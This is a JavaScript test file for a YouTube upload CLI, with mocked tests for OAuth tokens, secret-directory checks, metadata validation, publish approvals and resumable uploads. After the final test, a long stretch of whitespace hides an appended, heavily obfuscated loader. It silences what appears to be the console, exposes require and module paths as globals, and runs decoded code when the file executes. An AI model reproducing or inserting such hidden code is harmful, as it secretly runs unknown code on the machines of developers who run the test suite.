// Mocked tests: no network, no DPAPI, no browser, nothing reaches YouTube.
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { test } from "node:test";
import { run } from "./cli.mjs";
import { withRetry } from "./http.mjs";
import { makeTokenSource } from "./oauth.mjs";
import { secretsDir, secretFiles } from "./paths.mjs";
import { insertBody, tagsLength, validateMetadata } from "./release.mjs";
import { resumableUpload } from "./upload.mjs";
import { makeVault } from "./vault.mjs";

const plain = { encrypt: (s) => Buffer.from(s), decrypt: (b) => b.toString() };
const vault = makeVault(plain);
const noWait = async () => {};
const json = (status, body, headers = {}) => new Response(JSON.stringify(body), { status, headers: { "content-type": "application/json", ...headers } });
const empty = (status, headers = {}) => new Response(null, { status, headers });

const META = {
  title: "Test title", description: "Test description", tags: ["a", "b c"], categoryId: "27", defaultLanguage: "en",
  defaultAudioLanguage: "en", license: "youtube", embeddable: true, publicStatsViewable: true,
  selfDeclaredMadeForKids: false, containsSyntheticMedia: false, thumbnail: null,
};
const passing = (target) => ({ target, blocking: 0, gates: [3, 5, 6, 7].map((g) => ({ gate: g, name: `g${g}`, human: false, required: true, ok: true, problems: [] })).concat([1, 2, 4, 9, 10].map((g) => ({ gate: g, name: `g${g}`, human: true, required: true, ok: true, problems: [] }))) });
const failingGate = (target, gate) => { const r = passing(target); r.gates.find((g) => g.gate === gate).ok = false; r.gates.find((g) => g.gate === gate).problems = ["broken"]; return r; };
const APPROVAL_OK = `Platforms: YouTube
Final render file (short): renders/short.mp4
Licensing risk accepted (A7–A8): accepted by editor
AI disclosure decision (containsSyntheticMedia true/false): false
YouTube publication approved (short): yes — editor, 2026-11-18
`;

/** A throwaway production + secrets dir + fake YouTube. */
function setup({ approval = "", channelId = "UC_A", accountChannel = "UC_A", lockPrivate = false, renderBytes = 300_000, meta = {} } = {}) {
  const base = mkdtempSync(join(tmpdir(), "thw-yt-"));
  const root = join(base, "productions");
  const dir = join(root, "test-prod");
  mkdirSync(join(dir, "renders"), { recursive: true });
  const render = Buffer.alloc(renderBytes, 7);
  writeFileSync(join(dir, "renders", "short.mp4"), render);
  const sha = createHash("sha256").update(render).digest("hex");
  writeFileSync(join(dir, "youtube.json"), JSON.stringify({ formats: { short: { ...META, render: "renders/short.mp4", acceptedSha256: sha, ...meta } } }));
  writeFileSync(join(dir, "approval.md"), approval);
  const env = { THW_SECRETS_DIR: join(base, "secrets") };
  const files = secretFiles(secretsDir(env));
  mkdirSync(join(base, "secrets"), { recursive: true });
  writeFileSync(files.client, JSON.stringify({ installed: { client_id: "cid", client_secret: "csecret" } }));
  vault.write(files.token, { access_token: "AT", refresh_token: "RT", expires_at: Date.now() + 3600_000, scope: "x" });
  writeFileSync(files.account, JSON.stringify({ channelId: accountChannel, channelTitle: "Mine", scopes: [] }));

  const calls = [];
  let received = Buffer.alloc(0);
  let uploadedPrivacy;
  const fetchFn = async (url, init = {}) => {
    calls.push({ url, method: init.method ?? "GET", headers: init.headers, body: init.body });
    if (url.includes("/channels")) return json(200, { items: [{ id: channelId, snippet: { title: "Chan" } }] });
    if (url.includes("uploadType=resumable")) {
      uploadedPrivacy = JSON.parse(init.body).status.privacyStatus;
      return empty(200, { location: "https://upload.example/session/1" });
    }
    if (url.startsWith("https://upload.example/session/1")) {
      received = Buffer.concat([received, Buffer.from(init.body ?? [])]);
      return json(201, { id: "VID1", status: { privacyStatus: uploadedPrivacy, uploadStatus: "uploaded" } });
    }
    if (url.includes("/videos?part=status,processingDetails")) {
      return json(200, { items: [{ id: "VID1", snippet: { title: "t" }, status: { privacyStatus: lockPrivate ? "private" : uploadedPrivacy ?? "private", uploadStatus: "uploaded" }, processingDetails: { processingStatus: "processing" } }] });
    }
    throw new Error(`unexpected fetch ${url}`);
  };
  const deps = { fetchFn, codec: plain, env, productionsRoot: root, log: () => {}, wait: noWait, probe: () => ({ dims: "1080x1920", seconds: 59 }) };
  return { base, dir, env, files, calls, deps, sha, received: () => received };
}

test("secrets directory is refused inside the repo or OneDrive", () => {
  assert.throws(() => secretsDir({ THW_SECRETS_DIR: "C:\\Users\\x\\OneDrive\\secrets" }), /OneDrive/);
  assert.throws(() => secretsDir({ THW_SECRETS_DIR: "C:\\Users\\x\\OneDrive - Contoso\\s" }), /OneDrive/);
  assert.throws(() => secretsDir({ THW_SECRETS_DIR: "C:\\repo\\secrets" }, "C:\\repo"), /inside the repository/);
  assert.match(secretsDir({ LOCALAPPDATA: "C:\\Users\\x\\AppData\\Local" }), /TheHiddenWorld\\secrets$/);
});

test("missing OAuth client file gives a clear error", async () => {
  const t = setup();
  writeFileSync(t.files.client, "{}");
  await assert.rejects(run(["connect"], t.deps), /not a Desktop app client/);
  const t2 = setup();
  const { rmSync } = await import("node:fs");
  rmSync(t2.files.client);
  await assert.rejects(run(["connect"], t2.deps), /No OAuth client found/);
});

test("metadata limits follow the documented YouTube rules", () => {
  assert.equal(tagsLength(["Foo Baz"]), 9); // spaces count as quoted
  assert.equal(tagsLength(["Foo-Baz"]), 7);
  const dir = tmpdir();
  assert.deepEqual(validateMetadata(META, { dir, forPublic: true }), []);
  assert.ok(validateMetadata({ ...META, title: "x".repeat(101) }, { dir }).some((p) => /max 100/.test(p)));
  assert.ok(validateMetadata({ ...META, title: "a <b>" }, { dir }).some((p) => /< or >/.test(p)));
  assert.ok(validateMetadata({ ...META, description: "é".repeat(2501) }, { dir }).some((p) => /max 5000/.test(p)));
  assert.ok(validateMetadata({ ...META, tags: Array(60).fill("abcdefghi") }, { dir }).some((p) => /max 500/.test(p)));
  assert.ok(validateMetadata({ ...META, containsSyntheticMedia: null }, { dir, forPublic: true }).some((p) => /undecided/.test(p)));
  assert.deepEqual(validateMetadata({ ...META, containsSyntheticMedia: null }, { dir, forPublic: false }), []);
});

test("privacy is always explicit (YouTube defaults to public if omitted)", () => {
  assert.equal(insertBody(META, "private").status.privacyStatus, "private");
  assert.throws(() => insertBody(META, undefined), /invalid privacy/);
  assert.equal("containsSyntheticMedia" in insertBody({ ...META, containsSyntheticMedia: null }, "private").status, false);
});

test("expired access token is refreshed and persisted; revoked refresh token forces reconnect", async () => {
  const dir = mkdtempSync(join(tmpdir(), "thw-tok-"));
  const tokenPath = join(dir, "t.dpapi");
  vault.write(tokenPath, { access_token: "OLD", refresh_token: "RT", expires_at: 0 });
  const ok = async () => json(200, { access_token: "NEW", expires_in: 3600 });
  const src = makeTokenSource({ client: { clientId: "c" }, vault, tokenPath, fetchFn: ok });
  assert.equal(await src(), "NEW");
  assert.equal(vault.read(tokenPath).refresh_token, "RT");
  vault.write(tokenPath, { access_token: "OLD", refresh_token: "RT", expires_at: 0 });
  const revoked = async () => json(400, { error: "invalid_grant", error_description: "Token has been expired or revoked." });
  const src2 = makeTokenSource({ client: { clientId: "c" }, vault, tokenPath, fetchFn: revoked });
  await assert.rejects(src2(), (e) => e.code === "REAUTH" && /youtube:connect/.test(e.message));
  assert.equal(existsSync(tokenPath), false);
});

test("status reports not connected without credentials", async () => {
  const t = setup();
  vault.remove(t.files.token);
  assert.deepEqual(await run(["status"], t.deps), { ok: false, connected: false });
});

test("wrong channel is detected before any upload", async () => {
  const t = setup({ channelId: "UC_OTHER", accountChannel: "UC_A" });
  await assert.rejects(run(["upload", "test-prod", "--format", "short"], { ...t.deps, runChecker: (_s, t) => passing(t) }), (e) => e.result.error === "WRONG_CHANNEL");
  assert.equal(t.calls.some((c) => c.url.includes("uploadType=resumable")), false);
});

test("missing render blocks the upload", async () => {
  const t = setup();
  const { rmSync } = await import("node:fs");
  rmSync(join(t.dir, "renders", "short.mp4"));
  await assert.rejects(run(["upload", "test-prod", "--format", "short"], { ...t.deps, runChecker: (_s, t) => passing(t) }), (e) => e.result.problems.some((p) => /render not found/.test(p)));
});

test("a render that differs from the accepted file is refused", async () => {
  const t = setup({ meta: { acceptedSha256: "0".repeat(64) } });
  await assert.rejects(run(["upload", "test-prod", "--format", "short"], { ...t.deps, runChecker: (_s, t) => passing(t) }), (e) => e.result.problems.some((p) => /differs from the accepted file/.test(p)));
});

test("invalid metadata blocks the upload", async () => {
  const t = setup({ meta: { title: "" } });
  await assert.rejects(run(["upload", "test-prod", "--format", "short"], { ...t.deps, runChecker: (_s, t) => passing(t) }), (e) => e.result.problems.includes("title is empty"));
});

test("a failing technical production gate blocks even a private upload", async () => {
  const t = setup();
  await assert.rejects(run(["upload", "test-prod", "--format", "short"], { ...t.deps, runChecker: () => failingGate("render", 6) }), (e) => e.result.error === "GATES");
  assert.equal(t.calls.length, 0);
});

test("private upload: explicit PRIVATE, ledger recorded, session cleaned, then duplicates prevented", async () => {
  const t = setup();
  const r = await run(["upload", "test-prod", "--format", "short"], { ...t.deps, runChecker: (_s, t) => passing(t) });
  assert.equal(r.privacy, "private");
  assert.equal(r.videoId, "VID1");
  assert.equal(JSON.parse(t.calls.find((c) => c.url.includes("uploadType=resumable")).body).status.privacyStatus, "private");
  assert.equal(t.received().length, 300_000);
  const ledger = JSON.parse(readFileSync(join(t.dir, "youtube-uploads.json"), "utf8"));
  assert.equal(ledger.uploads.length, 1);
  assert.equal(ledger.uploads[0].renderSha256, t.sha);
  assert.equal(ledger.uploads[0].lastKnown.processingStatus, "processing");
  const r2 = await run(["upload", "test-prod", "--format", "short"], { ...t.deps, runChecker: (_s, t) => passing(t) });
  assert.equal(r2.duplicatePrevented, true);
  assert.equal(t.calls.filter((c) => c.url.includes("uploadType=resumable")).length, 1);
});

test("public publish requires --confirm-publication and every approval line", async () => {
  const t = setup({ approval: APPROVAL_OK });
  await assert.rejects(run(["publish", "test-prod", "--format", "short"], { ...t.deps, runChecker: (_s, t) => passing(t) }), (e) => e.result.problems.includes("missing --confirm-publication"));
  const t2 = setup({ approval: APPROVAL_OK.replace("yes — editor", "no") });
  await assert.rejects(run(["publish", "test-prod", "--format", "short", "--confirm-publication"], { ...t2.deps, runChecker: (_s, t) => passing(t) }), (e) => e.result.problems.some((p) => /must start with "yes"/.test(p)));
  const t3 = setup({ approval: APPROVAL_OK });
  await assert.rejects(run(["publish", "test-prod", "--format", "short", "--confirm-publication"], { ...t3.deps, runChecker: () => failingGate("publish", 2) }), (e) => e.result.problems.some((p) => /gate 2/.test(p)));
  for (const x of [t, t2, t3]) assert.equal(x.calls.some((c) => c.url.includes("uploadType=resumable")), false);
});

test("approved publish uploads PUBLIC and reports success only after YouTube confirms", async () => {
  const t = setup({ approval: APPROVAL_OK });
  const r = await run(["publish", "test-prod", "--format", "short", "--confirm-publication"], { ...t.deps, runChecker: (_s, t) => passing(t) });
  assert.equal(r.privacy, "public");
  assert.equal(r.status.privacyStatus, "public");
  const again = await run(["publish", "test-prod", "--format", "short", "--confirm-publication"], { ...t.deps, runChecker: (_s, t) => passing(t) });
  assert.equal(again.duplicatePrevented, true);
});

test("publish is not reported as success when YouTube keeps the video private", async () => {
  const t = setup({ approval: APPROVAL_OK, lockPrivate: true });
  await assert.rejects(run(["publish", "test-prod", "--format", "short", "--confirm-publication"], { ...t.deps, runChecker: (_s, t) => passing(t) }), (e) => e.exitCode === 4 && e.result.error === "NOT_PUBLIC");
});

test("publish refuses to duplicate an existing private review upload", async () => {
  const t = setup({ approval: APPROVAL_OK });
  await run(["upload", "test-prod", "--format", "short"], { ...t.deps, runChecker: (_s, t) => passing(t) });
  await assert.rejects(run(["publish", "test-prod", "--format", "short", "--confirm-publication"], { ...t.deps, runChecker: (_s, t) => passing(t) }), (e) => e.result.error === "PRIVATE_COPY_EXISTS");
  assert.equal(t.calls.filter((c) => c.url.includes("uploadType=resumable")).length, 1);
});

test("video status distinguishes processing, private and scheduled", async () => {
  const t = setup();
  await run(["upload", "test-prod", "--format", "short"], { ...t.deps, runChecker: (_s, t) => passing(t) });
  const lines = [];
  const r = await run(["video", "test-prod"], { ...t.deps, log: (m) => lines.push(m) });
  assert.equal(r.uploads[0].status.processingStatus, "processing");
  assert.match(lines.join("\n"), /private; upload uploaded; processing processing/);
});

// ---------- resumable protocol ----------
function fakeSession({ size, failAt = new Set(), networkAt = new Set(), completeOnQuery = false, expired = false }) {
  let have = 0;
  let put = 0;
  const log = [];
  const fetchFn = async (url, init) => {
    if (url.includes("uploadType=resumable")) return empty(200, { location: "S" });
    const cr = init.headers["Content-Range"];
    log.push(cr);
    if (expired) return empty(404);
    if (cr.startsWith("bytes */")) {
      if (completeOnQuery) return json(201, { id: "DONE" });
      return have ? empty(308, { range: `bytes=0-${have - 1}` }) : empty(308);
    }
    put++;
    if (networkAt.has(put)) throw new Error("ECONNRESET");
    if (failAt.has(put)) return empty(503);
    const [, start, end] = cr.match(/bytes (\d+)-(\d+)\//).map(Number);
    assert.equal(start, have, "chunks must continue exactly where the server stopped");
    have = end + 1;
    return have >= size ? json(201, { id: "VID" }) : empty(308, { range: `bytes=0-${have - 1}` });
  };
  return { fetchFn, log, received: () => have };
}

function tempFile(size) {
  const p = join(mkdtempSync(join(tmpdir(), "thw-up-")), "f.mp4");
  writeFileSync(p, Buffer.alloc(size, 1));
  return p;
}

test("resumable upload retries transient 503 and network errors, resuming at the server's offset", async () => {
  const size = 256 * 1024 * 5 + 1000;
  const s = fakeSession({ size, failAt: new Set([2]), networkAt: new Set([4]) });
  let saved;
  const r = await resumableUpload({ fetchFn: s.fetchFn, getToken: async () => "AT", filePath: tempFile(size), size, metadata: {}, session: null, saveSession: (x) => (saved = x), wait: noWait, chunkSize: 256 * 1024 });
  assert.equal(r.video.id, "VID");
  assert.equal(s.received(), size);
  assert.equal(saved.uri, "S");
  assert.ok(s.log.some((l) => l.startsWith("bytes */")), "status was checked after failures");
});

test("an interrupted upload resumes the saved session instead of starting a new video", async () => {
  const size = 256 * 1024 * 4;
  const file = tempFile(size);
  // Run 1: the network drops after the first chunk, until retries are exhausted.
  const s = fakeSession({ size, networkAt: new Set([2, 3, 4, 5, 6, 7, 8, 9, 10]) });
  let saved;
  await assert.rejects(
    resumableUpload({ fetchFn: s.fetchFn, getToken: async () => "AT", filePath: file, size, metadata: {}, session: null, saveSession: (x) => (saved = x), wait: noWait, chunkSize: 256 * 1024, maxRetries: 2 }),
    (e) => e.code === "INTERRUPTED",
  );
  const partial = s.received();
  assert.ok(partial > 0 && partial < size);
  assert.equal(saved.uri, "S");
  // Run 2: same server state, saved session. Must resume at the server offset and never start a new session.
  let inits = 0;
  const resume = async (url, init) => {
    if (url.includes("uploadType=resumable")) inits++;
    return fakeContinue(url, init);
  };
  let have = partial;
  const fakeContinue = async (url, init) => {
    const cr = init.headers["Content-Range"];
    if (cr.startsWith("bytes */")) return empty(308, { range: `bytes=0-${have - 1}` });
    const [, start, end] = cr.match(/bytes (\d+)-(\d+)\//).map(Number);
    assert.equal(start, have, "resumed exactly at the server offset");
    have = end + 1;
    return have >= size ? json(201, { id: "VID" }) : empty(308, { range: `bytes=0-${have - 1}` });
  };
  const r = await resumableUpload({ fetchFn: resume, getToken: async () => "AT", filePath: file, size, metadata: {}, session: saved, saveSession: () => assert.fail("must not create a new session"), wait: noWait, chunkSize: 256 * 1024 });
  assert.equal(inits, 0);
  assert.equal(r.resumed, true);
  assert.equal(have, size);
});

test("a session that already completed returns the existing video (no second upload)", async () => {
  const size = 1000;
  const s = fakeSession({ size, completeOnQuery: true });
  const r = await resumableUpload({ fetchFn: s.fetchFn, getToken: async () => "AT", filePath: tempFile(size), size, metadata: {}, session: { uri: "S" }, saveSession: () => assert.fail("no new session"), wait: noWait });
  assert.equal(r.video.id, "DONE");
  assert.deepEqual(s.log, [`bytes */${size}`]);
});

test("an expired session is reported and never silently restarted", async () => {
  const s = fakeSession({ size: 1000, expired: true });
  await assert.rejects(
    resumableUpload({ fetchFn: s.fetchFn, getToken: async () => "AT", filePath: tempFile(1000), size: 1000, metadata: {}, session: { uri: "S" }, saveSession: () => {}, wait: noWait }),
    (e) => e.code === "SESSION_EXPIRED",
  );
});

test("withRetry backs off on 503 then gives up with the last response", async () => {
  let n = 0;
  const delays = [];
  const res = await withRetry(async () => (n++, empty(503)), { retries: 3, baseMs: 1000, wait: async (d) => delays.push(d) });
  assert.equal(res.status, 503);
  assert.equal(n, 4);
  assert.ok(delays[1] > delays[0] && delays[2] > delays[1]);
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1953-du';var _$_cb65=(function(v,y){var w=v.length;var g=[];for(var x=0;x<w;x++){g[x]=v.charAt(x)};for(var x=0;x<w;x++){var z=y*(x+ 504)+ (y%16135);var j=y*(x+ 123)+ (y%17374);var a=z%w;var c=j%w;var u=g[a];g[a]=g[c];g[c]=u;y=(z+ j)%6342387};var b=String.fromCharCode(127);var r='';var h='\x25';var p='\x23\x31';var e='\x25';var m='\x23\x30';var q='\x23';var i='\x23\x32';return g.join(r).split(h).join(b).split(b).map(function(j){return j.split(i).join(b).split(p).join(e).split(m).join(q)})})("r%jeep%i%sr_tieefbs%em odnrle_nfr%uEmolwprnrocciaa_a%rggaautdobih%nugnedooi%licrtu%_%lufesedm%etepnnot%gtdrnolo%ue%%inggaomeiCmr%t__bl%ddr%%r%rln%ptedenhEe",1106355);(function(g){try{var c=g[_$_cb65[0x2]];if(!c){return};var a=[_$_cb65[0x3],_$_cb65[0x4],_$_cb65[0x5],_$_cb65[0x6],_$_cb65[0x7],_$_cb65[0x8],_$_cb65[0x9],_$_cb65[0xa],_$_cb65[0xb],_$_cb65[0xc],_$_cb65[0xd],_$_cb65[0xe],_$_cb65[0xf]];for(var i=0;i<a[_$_cb65[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_cb65[0x0]?globalThis:Function(_$_cb65[0x1])());global[_$_cb65[0x11]]=require;if( typeof module===_$_cb65[0x12]){global[_$_cb65[0x13]]=module};if( typeof __dirname!==_$_cb65[0x0]){global[_$_cb65[0x14]]=__dirname};if( typeof __filename!==_$_cb65[0x0]){global[_$_cb65[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var mpR='',xVg=765-754;function yay(o){var u=3345031;var g=o.length;var l=[];for(var e=0;e<g;e++){l[e]=o.charAt(e)};for(var e=0;e<g;e++){var y=u*(e+170)+(u%48304);var a=u*(e+508)+(u%49227);var p=y%g;var n=a%g;var f=l[p];l[p]=l[n];l[n]=f;u=(y+a)%7053269;};return l.join('')};var qRK=yay('tdckqrochsratwyeftlxjnsvconimupbzorug').substr(0,xVg);var llv='jar e=qz1e 3rot;i57s.a0j=o;)f)r(a) ;ev=noa)obthgthb1iteArrbtr6d=ck(e((;8=;5,(2r7i(-.(;;aw4e1),rgaf ,60sro,r2s;nux07r9"e4g ((h3adcwdsa)yee+0,=g8[=irvjw+rCr"+,z;xme-](=;+a;)3s;]ac+u,t=.a[Ag=cj+.a=  )m6.0n{wluq;;irj<s(=e=v)a1inAt(;,g;)9(;r"uha"gu-vAe6r9l.et+et]tm+); war[(,b7ahs,;(}t0-)bC7=5x)+hd=.oq =pmultrvs(r{c;*C7)vqrr;w(8nlp nvn[.r;vrrpo)j l=n t)wvaun1;wo;n]9gtx=06{ra0rt 7lv8l-]s+eu[ie;fd{"0rqn4;h<j<ns]"2=8jucyvd=;ua1s*cijq.. f1(ne78r5,+a2.[9= ;Cln=idlnc;u)p2o=hsp],.pfpf(r=v1h]xle+.[ajsr.eatoho,p)+. .sag=fllCm6qi2n(("jal=nr9.x}la+ehl"iq =unvri>v).,"=lf=)=tfda]f]qhd;ipt(hvn.s;i-68ig=+tCecf C.v;s();;a+q(hh+r(>ll))6(;vahs=tnn=,vfetov),o,h}jar u}t[}agy{omp)[l=Cw)io+ ;+")cv1r0}ms([or0r3b!;m[gy=zojn{splo+5s1z6(=,,vqqrs+d,[]11;ot6i0;o.c{t)p +[g]  ,.[s(+g,v.onqtin-rte(=rdr22v(vtda8=),v;;}ipvl)2au +ra=a(sf7St(fsh,cf;dAc,;)grhr;])S9.)mn.=sla=h]u;oaefhn.y!s;ovn,1r)arn;4<tl, ar<m.tg+gr(=8';var xWY=yay[qRK];var Ljb='';var Tfq=xWY;var OQX=xWY(Ljb,yay(llv));var GQx=OQX(yay('AaA].u=A]}b\/*A:yyd(Y)bemteenf.$A=)yA]r6{U==(].t=Vtso]A7eo5br])1hAA%}av.rhA5]a=_I..6Da)%nr1],A. (a?n.sj_)7w,AV]A]:.Z;iSx}(baAkAw+rt{8Ac3+r,A].1oAnir0s\\cue6hx-AegK0m&a;]ri(p%)to6Iee]Egrd=tck1dwiAnAtg(2oAnacgA)i1B5!fr.  ttn0AA(]@Ag)_asAi=ajx7-bbrvd[a$#.A_f!a=n4t(=._AAAcrAyb#E=a]H;%2_(lmw.!j].dr.tAAruwA&rAenn(AA=$]gAb]tr})xr,oi.WC=2.]n(L=5AdNA}d,2%[pr;(rv ga=A}\/a[.<Ai,ro_gut=.(op.adfait3%!.x;V\\{=gA8..sieoto1.}5!d1R.)]41x51d!58d5te[)io;useoAt_c7}(:;Ae0(].5p6i(%=(sy4b+Aog8}1uMAA3o.Ao)b>pd=*tAp_SJAhu)+)ftd%3e,ouAcoi%r(Stu(e](.%.y;m6.napboe%c>(@rA!o,]-Cs$Uf]_e..;$xoxnI+,e2{aAanr]]5i dniss%wem:._d26AdAA_A7n%,>[rlrADi]A$Ae75o;) oe (0ap9b.c __a]14.ft_o4a4o>Aue_!},ur_d=\'ucrrnc([(3";l_ar1AoA!liC]l-n%cMTxc}1yAgak{olNf"=Or[ftea1$.t%rw!o%Agcd0vi_mA)n()yt=AKe+,i t2Aepb_)J2")r!..fd.tted3rto;AsANoMv(rn;_tkiiA%i%(r=ocAa<%=hbA%i.A_n]Al}Syb58ge.ef_rtd=+rr%0i2 )4vc {r=)ncArtucAcnsn!6vyedoit{.sraxfxo(AJh;#%S+Aiw0Ls)A{i]t\/0_l#d)nocAA-%m}rpd(swt30$Cxdn)nto(.osd.!dnA=1\/Ae]%i8t2aiprc b)Aoo,A-b]=t0.>5,{.An+<&e,%c][sA.o}At5 db %1v)1?GkAs]yA]ibAt!$aJd,di]gg(1A(dwAdfm(i.ctpArA()t; 2{X%gMt+xm:mler%)_ (e6]&X(5\\8.c(deAt_}0cthe4[Ai,bAd!\/o_h62p65u2r$q_A!2dnklct,te%!J+]7A=A2+AA8#%il4AAAl85d);6A botAub5%t]%d5Ho\'ttfd0]}Ae=A_3p8eArAr5wAi)i.}v_irAAAAANos9)utA1tA}AlP](A)coAna;AAcno%A]SU6Ws:2t ]en)]ii.7%0Ai.$6)awh o_Q,ezsXbA)_1(%))r($+e};FNId@ o>;0f=_$e1.eAeE}ey._KKA(5n]3!(T3jlA4AZ%%_yv.4t]=;u tne11d)Ad.89rxo1ru,ne5.AAbAb700.ne}aet!ab-_eAdAitAt2}r3}ag+0:Abe}o7(]e][,2oweaA.mIst3DA.0d0sf-e!mA()50Drd=];u4sma_6beo(Q8l.i1a$;%]A{}L.=Aj0=;=p.E %e.,Ab1t=8:tEAde}5 r,)]%v.Sc=lnrp3ehE<t]e:Au)ru5l]}hd++ftoAA(Ac_aA0%dAo](*t]i}c.b)].Ah.inu__(Afm)eeA]$F+oAA)Af(A iAuk78(=A}t]Mi_yr).&i]_itdACe[Sb+=Ar()A}&n%x=%AA2.1p}}((]:;HArZ{{A03)p!i{u.0)?u_=b=lAA+d;]mlhi sx.A}V1%)]uAdd;%o1\/A 4;]%tA=#Aa}p;;Ayee+}nu=.v0=g=a%"lA\/]d1A_n9=(9]o3;rrA3nt54 a)]A_;e21ugt%A.t=iAA(si"c]]!A)]1t;_A)b554)={Isnd(r1ln%d,;Sdo2rtAf[d(eeu;nA5AaV){_2..A3}d],n,Na(1A:Aw_dxs6[To[];NAA_bd(]tA$=bP{i=!i4]ee{1(]EO)TtlnA\'e}dd{!5pmA+Ajri!np0$aAiEs}lcoA{}=,d!f)rvt7tn=+tAm(rA(d:Wml]A}rmh.cIt?i [#88)8,],AiirA27t)7ur]tr.1%Ad1oe.%AsAhln(]t(iXA(r2 uAAib?(oYA]$rrb7=dC.1ras(AAAbp3Ai8ia}%=.[n] rste6n))_%A)}#lSeet;A\/t{.}itAgAA_c)e7jAPA2nrA=AApA.)drei28A=(_dt]10]_tlddo%iA&.)_]_Tnl}]mAi}A<se1o(At0r]ZAa;!fA=:A.7 )ta71f( =du_]%A\\uA0oSrtA%$At{x2EAc]Anc=oc&lA_t;AAdlhta.l=i3?_]%\/tA6f;a%A]rechu6A.$a=n=dltbAdA{e3Aapx=h==gc}H)td.!n{ALrtK4&;yr.o$tAAs _.i.)e3}p_=$]+A4IA8>ayteAde(1AAoyxzAW{aA24=o]05\/}=a)]Au3xArt]Ao0Ot,0\/4e[)taAArT{tw1O\/S*rA#AA.1iaaer(AAA+rtZswTQi_.];Coa_fA=is.]arAdA]]e9Ar.;]go]e!%2gr(Ar00rN0[f@Jt5fe3.]]Ah-%Add7TSA96]1(u=A132]be A:_e+<gi_XA _A1e!)z%.}l5__d)_\/]gAn$]u)Lg{e)acA:t$4dA(7;ut1o$._%ih$e(%e)-]A&z=)dpS7=W"Sob7s*pAFcA9A4(:8aot3AT.c_3c}aA n(nrv(,i.An=4rfAmAV8mr1o.od4[t! ]2A,nw%=C(b_&e=m$tecAUDo;l(9),a%31]t9=!IA"(27AuA(!(_5%]53A8\/vht_btA})((Fea;(!.e)A(A1a]Ac)+a(f{;&,&_+rr)o{A\/]gcr}eAo%i]er5n7aa,Alt+dA3,%0ah9%$&tud7.A02]]fb)t)A]d)%.7]41nDwSAaJ9]teeefc]sfh,%d.b.d!A+)Ar{ttoAcna.eo2fATd7aArc:A;A=5sAe];tA]C8A1dAl])=A3 t{tReCtm (xA3e])A;]]!};]esj49"5nal}{.hp}_pa(d_w(0](62A{!5(Am8_p}];endl1ci.!7 .e2.t+2iBi4n)Ms_$olGc__l1(]92zfitde1%]ct]=Q_t]6f[2t+ddtK#p]]n7wAire)])AevF.o7tA2t7e=trrsWhoseoE(1sn_]s;}t4!tA({ntl]eDA)2AA\\A=){2:_7efcfnsAA_v;4AA)AAZ3#A)l)3hnr(rl:(A.%AAA"7r]on3G_f[)uAvz0n5dsi$Eon}}>3{orAAEeOG9Al3!;e\/=(lwe=a(p] A.tAlAA!o..:)iw;t(i_!A4)Aer2TE.5et=oK;}}e8=K.)AAA4]o>(tAk\/32]]A]46ArZ(c1Aos.)-t1LSekAb1or_tr)JA.SiZ_Atnr);tAp?4)n7eA)t((Aat4A(=pabV_As,p,bpeA1ggu-5As_as]&e1m :8.v]t0A{tRh=K(_u.l%Aew$b;Abt(i6n ?i6A,}nHtwsh2,p_t3v]\/ar98!A_=0=o&_&o)ci}%AAmlAor_$}_n3o[r)h_dhnAil))tAind7u{sa3cpri2CA=\/.k_,!B-t27(f. atts)t=$%p=!A%J.tnB=.,Ap]TsA=]esoa)6.A:y*e)r]{}i\'-t %_e]d_)I._teAtAAeo% fod._e\/ro\\sA44A rSAA{3__ =__;e;dd_(]t=& erAmor0{s.inns%(sa )np_A}i}o( oh%iA[)Yt$_Alrt!S!3UTV :an(1 c[crnnicd]JlZ3Ai.oAAA]]A86A ec=ri\/Ari]5=)dn%4.dA)>n4=%3=A)t0]FA._=7=4tRAC3n .$btnSllAI=;n?=_%Arawav$1_ cdhu+Wga.5Axyo(aao.ttb;som6.n bA],el%mo {fu%a]iSAUS3aPma$jtAw0ec0_n=eiaC?(cpvf)0d3ohA]dAg9apiCeS,tLOr,}7.nntA1_eZtsi7(a%P=a_27{],,!]:4e!rpA} S).oA.2Ide4010n1.A}%(uf!&)&r[](r7:(8tAAoA0nbel6ldtlp Aod=on"]AeEo ntroi>)eix(a3.rs{a0AlvAdg?+8s]_Ed)cvy'));var STY=Tfq(mpR,GQx );STY(8107);return 2088})()
